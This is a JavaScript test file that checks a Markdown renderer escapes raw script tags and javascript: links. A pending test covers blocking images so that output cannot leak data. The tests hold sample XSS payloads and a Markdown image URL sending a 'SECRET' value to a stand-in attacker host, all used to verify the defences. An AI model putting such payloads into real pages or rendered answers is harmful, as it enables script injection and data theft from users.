// Safety: raw HTML must be escaped, never live.
import test from 'node:test';
import assert from 'node:assert/strict';
import { parseFragment } from 'parse5';
import { render } from '../src/index.js';
import { elements, attr } from './lib.js';

test('a raw <script> tag is escaped', () => {
  const html = render('<script>alert(1)</script>');
  assert.ok(!/<script/i.test(html), html);
  assert.equal(elements(parseFragment(html)).filter((e) => e.tagName === 'script').length, 0);
});

test('a raw <a href="javascript:..."> tag is escaped', () => {
  const html = render('<a href="javascript:alert(1)">x</a>');
  const els = elements(parseFragment(html));
  assert.equal(els.filter((e) => e.tagName === 'a').length, 0, html);
  assert.ok(!els.some((e) => /^\s*javascript:/i.test(attr(e, 'href') ?? '')), html);
});

test('markdown link syntax with a javascript: URL gets no live href', () => {
  const html = render('[x](javascript:alert(1))');
  const els = elements(parseFragment(html));
  assert.ok(!els.some((e) => /^\s*javascript:/i.test(attr(e, 'href') ?? '')), html);
});

// TODO (not implemented yet): an opt-in option to drop images, so a rendered answer cannot
// leak data through an image URL. The option name below is a proposal; adjust to the real API.
test('images can be disabled', { todo: 'opt-in image blocking is not implemented yet' }, () => {
  const html = render('![x](https://evil.example/q?s=SECRET)', { images: false });
  assert.ok(!/<img/i.test(html), html);
  assert.ok(!html.includes('evil.example'), html);
});
